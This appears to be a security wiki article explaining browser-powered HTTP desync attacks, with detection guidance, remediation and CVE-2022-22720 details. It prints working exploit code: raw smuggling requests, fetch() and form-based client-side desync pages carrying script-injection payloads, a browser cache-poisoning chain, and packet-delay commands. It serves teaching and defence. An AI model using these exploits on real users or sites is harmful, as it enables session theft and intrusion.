# Browser-Powered Desync

Browser-powered desync attacks remove request smuggling's biggest prerequisite — a shared front-end-to-back-end connection — by making the *victim's own browser* the engine that desynchronises its connection to the target.

> [!warning] Authorised use only
> These attacks weaponise a real person's browser and a real person's cookies. A working proof of concept executes attacker-controlled requests **as the victim, from the victim's network position** — frequently inside a corporate perimeter. The probes hold sockets open for up to a minute at a time and routinely knock over connection pools. Run them only against systems you own or that are named explicitly in a signed authorisation covering HTTP desync testing, and only against test accounts and test browsers. Never deliver a client-side desync exploit page to anyone who has not consented in writing.

---

## Overview

Every technique in the classic [[HTTP-Request-Smuggling]] family depends on the same architecture: a front-end proxy that pools back-end connections across users. No shared connection, no victim. That is why smuggling was traditionally a "you must have a CDN or load balancer" bug, and why single-server sites and intranet applications were assumed to be out of reach.

James Kettle's 2022 research, *Browser-Powered Desync Attacks: A New Frontier in HTTP Request Smuggling*, dismantled that assumption. The insight is simple to state and awkward to defend against: **browsers also reuse connections**. A browser keeps a pool of keep-alive HTTP/1.1 sockets to each origin and sends multiple requests down each one. If an attacker's page persuades the browser to send a request that desynchronises one of those sockets, the browser's *next* request on it — a real, cookie-bearing navigation to the target — gets the attacker's smuggled prefix glued onto the front.

The desync engine is the victim's browser, and no proxy is required anywhere in the chain. Three related techniques make up the class:

| Technique | Where the desync happens | Needs a proxy? | Needs a browser? |
| --- | --- | --- | --- |
| **CL.0 desync** | Front-end ↔ back-end | Yes | No |
| **Client-side desync (CSD)** | Browser ↔ server | No | Yes |
| **Pause-based desync** | Either, depending on variant | Server-side variant: yes | Client-side variant: yes, plus MITM |

CL.0 is the server-side foundation the browser-driven variants build on, so start there.

---

## CL.0 desync

CL.0 is a desync where the second parser behaves as though `Content-Length` were **zero** — it stops reading at the end of the headers and treats the body as the start of a new request. No `Transfer-Encoding`, nothing malformed: the request is entirely specification-compliant, which is why it slips past normalising front-ends and, crucially, why a browser can send one.

Servers fall into this state when they generate a response **without ever reading the body**: **static files** (`/favicon.ico`, `/robots.txt`, `/assets/logo.png`), **server-level redirects** such as `/example` → `/example/` handled by the web server rather than the application, **error paths** (overlong URLs, malformed paths, rejected encodings), and any endpoint that simply **is not expecting a `POST`** and short-circuits. The common thread: the code that produced the response never consumed the body, and the server did not close the connection afterwards.

### The probe

Send a `POST` whose body is a partial request, then a normal follow-up request on the same connection:

```http
POST /vulnerable-endpoint HTTP/1.1
Host: vulnerable-website.com
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

GET /hopefully404 HTTP/1.1
Foo: xGET / HTTP/1.1
Host: vulnerable-website.com
```

Trace the bytes — the join is the whole trick. The body is exactly 34 bytes: `GET /hopefully404 HTTP/1.1\r\nFoo: x`, ending mid-header-value with no trailing newline. The follow-up `GET / HTTP/1.1\r\nHost: vulnerable-website.com\r\n\r\n` goes out immediately after it on the same socket.

- **Server honours `Content-Length`:** it consumes 34 bytes as the `POST` body, then reads `GET /` and answers the homepage. Normal.
- **Server ignores `Content-Length`:** it finishes the `POST` at the blank line after the headers, then parses what follows as a fresh request — `GET /hopefully404 HTTP/1.1`, then the header `Foo: xGET / HTTP/1.1` (the follow-up's request line absorbed into the `Foo` value), then `Host: vulnerable-website.com`, then the blank line. One request, and it is for `/hopefully404`.

**A `404` where you expected a `200` is your positive.** The follow-up request received the response to a path it never asked for.

An **H2.0** variant exists where sites downgrade HTTP/2 to HTTP/1.1 and the back-end ignores the downgraded `Content-Length` — see [[HTTP-2-Desync-Attacks]]. CL.0 on its own is server-side smuggling and unlocks the usual outcomes in [[Exploiting-Request-Smuggling]]. What makes it special is the next section.

---

## Client-side desync

A client-side desync (CSD) is a CL.0 desync triggered from a browser rather than a proxy. The attacker publishes a page; a victim visits it; the page's JavaScript poisons the victim's own connection to the target; the browser is then steered into that poisoned socket.

### Why the browser can send the payload

`fetch()` is heavily constrained cross-origin, but it retains exactly the three capabilities CL.0 needs: it can send a **`POST`** (the only method carrying a body), it can set an **arbitrary body** including `\r\n` bytes, and the browser computes `Content-Length` correctly for you. That is sufficient — and it is *not* sufficient for CL.TE or TE.CL, because a browser will not let you set `Transfer-Encoding`, `Content-Length`, `Connection`, or any other forbidden header name. CL.0 needs no header manipulation at all, which is precisely why it is the variant that crosses into the browser.

### The core exploit

```javascript
fetch('https://vulnerable-website.com/vulnerable-endpoint', {
  method: 'POST',
  body: 'GET /hopefully404 HTTP/1.1\r\nFoo: x',
  mode: 'no-cors',
  credentials: 'include'
}).then(() => {
  location = 'https://vulnerable-website.com/'
})
```

Each option is load-bearing:

- **`credentials: 'include'`** — Chrome partitions its socket pool by credentials mode, and navigations use the "with-cookies" pool. A `fetch()` sent without credentials poisons a pool the follow-up navigation never touches. This flag is the difference between a working exploit and a silent no-op.
- **`mode: 'no-cors'`** — sends the request without a preflight and without requiring a CORS response, and keeps the connection ID visible in the DevTools Network panel so you can verify both requests really shared a socket.
- **`.then(() => { location = ... })`** — the navigation must go out immediately, while the poisoned socket is still the most recently used one in the pool. Any delay lets a legitimate request consume the prefix instead.

If the desync vector is a **redirect** rather than a static file, `fetch()` transparently follows it and burns the socket. Force an error you can catch instead: use `mode: 'cors'` so the redirected response fails the CORS check, and hang the navigation off `.catch()`.

### Turning the poisoned socket into impact

**Capture the victim's request.** Smuggle a prefix pointing at a `POST` endpoint that stores and re-displays input — comment form, support ticket, profile field — with a `Content-Length` large enough to swallow the victim's real request. Their cookies, `Authorization` header, and CSRF token get stored as that field's value, and you read it back from your own account.

**Deliver XSS with a `HEAD` response.** A `HEAD` response supplies headers with no body, so it lends its `Content-Type: text/html` to whatever bytes follow:

```javascript
fetch('https://vulnerable-website.com/assets', {
  method: 'POST',
  body: `HEAD /404/?cb=${Date.now()} HTTP/1.1\r\nHost: vulnerable-website.com\r\n\r\nGET /x?x=<script>alert(1)</script> HTTP/1.1\r\nX: Y`,
  credentials: 'include',
  mode: 'cors'
}).catch(() => {
  location = 'https://vulnerable-website.com/'
})
```

The cache-busting `?cb=` parameter is not decoration. Browsers discard surplus bytes when several responses arrive at once — the *stacked-response problem* — so the research induces a deliberate ~500 ms server-side delay to separate them in time. This exact structure, targeting a financial-services site fronted by Akamai, is one of the disclosed case studies in the paper.

**Poison the browser cache with a redirect.** The most reliable delivery, because it survives the socket:

```javascript
fetch('https://vulnerable-website.com/desync-vector', {
  method: 'POST',
  body: 'GET /redirect-me HTTP/1.1\r\nFoo: x',
  credentials: 'include',
  mode: 'no-cors'
}).then(() => {
  location = 'https://vulnerable-website.com/resources/target.js'
})
```

The navigation to `target.js` lands on the poisoned socket and receives a redirect to attacker-controlled JavaScript. Chrome caches that redirect against the `target.js` URL. Later, when a legitimate page on the target loads `target.js`, the cached redirect fires and the attacker's script executes **in the target's origin**, long after the socket is gone. The follow-up must be a **top-level navigation**, because Chrome's HTTP cache is partitioned by top-level site.

To make one file serve both as the delivery page and as the injected script, the paper uses a polyglot of the shape:

```javascript
alert(1); /* <script> ...the fetch() above... </script> */
```

Loaded as HTML, only the `<script>` block runs. Loaded as JavaScript after the cached redirect, only `alert(1)` runs and the rest is a comment.

**Form-based delivery.** Where `fetch()` is unavailable or blocked, an HTML form with `enctype="text/plain"` smuggles `\r\n` through an input *name*:

```javascript
let form = document.createElement('form')
form.method = 'POST'
form.enctype = 'text/plain'
form.action = 'https://vulnerable-website.com/%2f'
let input = document.createElement('input')
input.name = '0\r\n\r\nGET /<svg/onload=alert(1)> HTTP/1.1\r\nHost: vulnerable-website.com\r\n\r\n'
input.value = ''
form.appendChild(input)
document.body.appendChild(form)
form.submit()
```

### Why intranet targets matter most

The victim's browser sits inside the victim's network. A client-side desync therefore reaches IP-restricted admin panels, intranet portals, and VPN appliances your scanner cannot touch from outside — and reaches them with the victim's session. The research names Cisco ASA WebVPN and Pulse Secure VPN among the affected products. This is what makes CSD qualitatively different from server-side smuggling, and why the scope conversation with your client must happen before, not after.

---

## Pause-based desync

Pause-based desync exploits **read timeouts**. Send the headers, promise a body, then wait. A server that times out, sends a response, and *leaves the connection open* has desynchronised itself: when you finally send the body, it is read as a new request.

### Server-side pause-based desync

Three conditions must hold: the front-end streams bytes to the back-end without buffering the whole request; the back-end's read timeout fires before the front-end's; and the back-end leaves the connection open after timing out.

Apache HTTP Server exhibited exactly this behaviour, particularly on server-level redirects it generated itself. NVD records the corresponding issue as **CVE-2022-22720**: *"Apache HTTP Server 2.4.52 and earlier fails to close inbound connection when errors are encountered discarding the request body, exposing the server to HTTP Request Smuggling"* — published 14 March 2022, CVSS v3.1 base score **9.8 (Critical)**, vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, classified under **CWE-444**; fixed in 2.4.53. NVD's single-CWE classification does not describe the full pause-based chain — framing it as a timeout-driven desync is PortSwigger's analysis, not the advisory's wording.

Because the attack turns on two independent timeouts firing in the right order, exploitation is a **race**. The paper's Amazon ALB plus Apache Varnish case required delaying the second half of the request to synchronise across two 60-second boundaries.

### Testing it

Burp Repeater cannot help here, because it stops once a response arrives. Turbo Intruder can pause and resume regardless:

```python
# Turbo Intruder — pause 60s after the header block, then send the body.
# Burp Suite is NOT installed on this machine; this configuration is quoted
# from PortSwigger's published documentation, not from local tool output.
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False)
    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=60000)
```

Two results appearing after the timeout, with the second matching the smuggled path (a `404` from `/hopefully404`, say), is the positive.

### Client-side pause-based desync

Browsers expose **no pause primitive** — you cannot make `fetch()` stall mid-body. The only documented route is an active machine-in-the-middle that delays TCP packets: pad the request so it spans multiple packets, hold the final one until the server's timeout fires, then release it. The paper demonstrates this with `tc-NetEm`:

```bash
# From the PortSwigger research paper. Delays matching packets by 61 seconds
# so the server's read timeout fires before the final packet arrives.
tc qdisc add dev eth0 root handle 1: prio
tc filter add dev eth0 protocol ip parent 1:0 prio 1 basic \
  match 'u32(u32 0x22ff05f2 0xffffffff at 16)' \
  and 'cmp(u16 at 2 layer network gt 0x02bc)' flowid 1:3
tc qdisc add dev eth0 parent 1:3 handle 10: netem delay 61s
```

The MITM requirement makes this the least practical member of the family — but it also means "we only support HTTPS" is not a mitigation, because the attacker manipulates packet timing, not content.

---

## Delivery constraints

These decide whether a lab finding becomes a real exploit. Work through them before writing the report.

| Constraint | Effect |
| --- | --- |
| **Target must be reachable over HTTP/1.1** | Browsers prefer HTTP/2 whenever ALPN offers it, and HTTP/2 is not poisonably reusable. A site fully on HTTP/2 is immune to CSD. |
| **Only `POST` carries a body** | `GET` cannot deliver a prefix from a browser. |
| **Forbidden header names** | No `Transfer-Encoding`, `Content-Length`, `Connection`, `Host` — so CL.TE and TE.CL are impossible from a browser. CL.0 and pause-based are the only options. |
| **`Content-Type` constrained** | Cross-origin `POST` without preflight is limited to CORS-safelisted types; the `text/plain` form trick works around this at the cost of a fixed prefix. |
| **Connection-pool partitioning** | `credentials: 'include'` is mandatory to poison the pool navigations use. |
| **Cache partitioning** | Chrome partitions the HTTP cache by top-level site, so cache-poisoning follow-ups must be top-level navigations, not subresource loads. |
| **Socket race** | The follow-up must be the very next request on that socket; latency, prefetch, and background requests all steal it. |
| **Stacked responses discarded** | Responses arriving together get truncated; a ~500 ms cache-buster delay separates them. |
| **`fetch()` follows redirects** | On redirect vectors use `mode: 'cors'` and `.catch()` to abort before the socket is consumed. |
| **Mixed content / no pause primitive** | The exploit page must be HTTPS; and with no way to stall `fetch()` mid-body, client-side pause-based desync needs an active MITM. |

---

## Impact

| Outcome | Requires | Typical severity |
| --- | --- | --- |
| Capture victim's cookies, `Authorization` header and CSRF token | CSD plus a store-and-reflect endpoint | Critical — account takeover |
| Execute JavaScript in the target's origin | CSD plus a `HEAD`-reachable or cacheable path | Critical |
| Persistent compromise via poisoned browser cache | CSD plus a cacheable static script URL | Critical — survives the socket |
| Reach IP-restricted intranet or VPN appliances as the victim | CSD against an internal host | Critical; usually out of scope unless explicitly negotiated |
| Server-side smuggling outcomes (control bypass, cache poisoning) | CL.0 or server-side pause-based | High |
| Connection-pool exhaustion | Pause-based probing at volume | Availability risk inherent to testing |

---

## Detection

> [!caution] Harder to test safely than classic smuggling
> Classic smuggling can be probed with a timing payload that produces a delay and nothing else. Browser-powered desync cannot. A CL.0 probe is a *live desync* the moment it succeeds — if you are wrong about connection sharing, you have corrupted a real user's request. Pause-based probing holds sockets for 60 seconds each and will exhaust a connection pool at modest concurrency. And a client-side desync proof of concept is, by construction, an exploit page that attacks whoever loads it. Get written authorisation that names desync testing specifically, agree a test window and a rollback contact, use dedicated test accounts and a clean browser profile, and never host the exploit page anywhere a real user could reach it.

The Web Security Academy's workflow, in order:

1. **Probe in Burp.** Send requests where `Content-Length` exceeds the actual body length. A **timeout** means the server is waiting for the missing bytes — normal. An **immediate response** means the server ignored the body — a candidate CL.0 vector. Sweep static files, server-level redirects, and error-producing paths.
2. **Confirm the vector.** Send the two-request sequence above on a single connection ("Send group in sequence — single connection" in Repeater) and check whether the first request's body changed the second response. A `404` for `/hopefully404` is confirmation.
3. **Verify in a real browser.** Repeat in Chrome with no proxy and no extensions. Not optional: Burp normalises framing in ways a browser does not, and plenty of Burp-confirmed vectors fail to reproduce natively. Use the DevTools Network panel's **Connection ID** column to prove both requests shared a socket.
4. **Identify a gadget.** Find what the smuggled prefix can usefully point at — a store-and-reflect endpoint, a `HEAD`-reachable path, a cacheable script URL, an open redirect.
5. **Construct the exploit.** Assemble the `fetch()`, choosing `credentials`, `mode`, and `.then()`/`.catch()` per the constraints table.
6. **Deploy against a consenting test browser only.**

Baseline first — clean request, recorded status, length, latency — as in [[Detecting-Request-Smuggling]], and disable automatic `Content-Length` recalculation in Repeater before you start ([[Request-Smuggling-Tooling]]).

### Defensive detection

- Alert on `POST` requests to **static file paths and redirect endpoints** with a non-zero `Content-Length`. Legitimate traffic almost never does this; it is the cleanest CL.0 signature available.
- Log request bodies whose first bytes match an HTTP method token followed by a path and `HTTP/1.1`.
- Watch for a spike in requests that time out mid-body from one source — the pause-based signature.
- Monitor for header values containing an embedded request line; that is the absorbed follow-up request.

---

## Remediation

The mitigations below follow the research paper's recommendations. None are payload filters, because there is no malicious payload — every request involved is specification-compliant.

1. **Use HTTP/2 end to end.** HTTP/2's binary framing carries an explicit, unambiguous length, and browsers do not reuse HTTP/2 connections in a way CSD can exploit. This single change eliminates client-side desync outright.
2. **Do not downgrade HTTP/2 to HTTP/1.1.** Downgrading reintroduces the class as H2.0 and H2.TE. If the back-end cannot be upgraded, treat the downgrade point as a security boundary and validate rigorously there.
3. **Treat every request as independent.** Never let state from one request on a connection influence parsing of the next, and never assume a request has no body because its method or target usually implies one.
4. **Close the connection on any server-level exception.** The direct fix for CVE-2022-22720's class: if the server generates a response without reading the body, or errors while discarding it, close rather than leave a half-consumed socket open.
5. **Always consume or reject the body.** Static-file, redirect, and error handlers must either read `Content-Length` bytes and discard them, or return `400`/`411` and close. Silently ignoring the body is the bug.
6. **Support chunked encoding fully, or reject it and reset.** Partial support is worse than none.
7. **Make read timeouts close the connection.** A request that times out mid-body leaves the connection in an unknown state — tear it down instead of responding and continuing.
8. **Do not write your own HTTP server.** These bugs cluster in bespoke and appliance-embedded HTTP stacks; use a battle-tested implementation and keep it patched.

---

## References

- [PortSwigger Research — Browser-Powered Desync Attacks: A New Frontier in HTTP Request Smuggling (James Kettle, 2022)](https://portswigger.net/research/browser-powered-desync-attacks)
- [PortSwigger Web Security Academy — Browser-powered request smuggling](https://portswigger.net/web-security/request-smuggling/browser)
- [PortSwigger Web Security Academy — CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser/cl-0)
- [PortSwigger Web Security Academy — Client-side desync attacks](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync)
- [PortSwigger Web Security Academy — Pause-based desync attacks](https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync)
- [NVD — CVE-2022-22720 (Apache HTTP Server ≤ 2.4.52, fails to close inbound connection when discarding the request body)](https://nvd.nist.gov/vuln/detail/CVE-2022-22720)
- [Apache HTTP Server 2.4 security vulnerabilities](https://httpd.apache.org/security/vulnerabilities_24.html)
- [RFC 9112 — HTTP/1.1 message syntax and framing, §6 message body](https://www.rfc-editor.org/rfc/rfc9112#section-6)
- [Fetch Standard — forbidden request headers and CORS-safelisted request headers](https://fetch.spec.whatwg.org/)

---

## Related

- [[HTTP-Request-Smuggling]] — the parent desync class and the framing theory every technique here builds on.
- [[Request-Tunnelling]] — the other branch of the family that works without a shared back-end connection.
- [[CL.TE-Request-Smuggling]] — the classic variant a browser cannot send, and the reason CL.0 exists.
- [[HTTP-2-Desync-Attacks]] — the downgrade mechanics behind the H2.0 variant of CL.0.
- [[Detecting-Request-Smuggling]] — baselining and differential detection that the CL.0 probe extends.
- [[Exploiting-Request-Smuggling]] — the server-side outcomes a confirmed CL.0 desync unlocks.
- [[Request-Smuggling-Tooling]] — Repeater configuration, Turbo Intruder, and HTTP Request Smuggler.
- [[Web-Cache-Poisoning]] — the shared-cache counterpart to the browser-cache poisoning shown here.
- [[Same-Origin-Policy]] — the boundary a client-side desync steps around by executing in the target's origin.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — why `mode: 'cors'` and `mode: 'no-cors'` behave so differently in these exploits.
- [[Cross-Site-Scripting(XSS)]] — the usual final payload once you control a response in the target's origin.
- [[Lab-Host-Validation-Bypass-via-Connection-State-Attack]] — the closest existing lab, exploiting per-connection state assumptions.
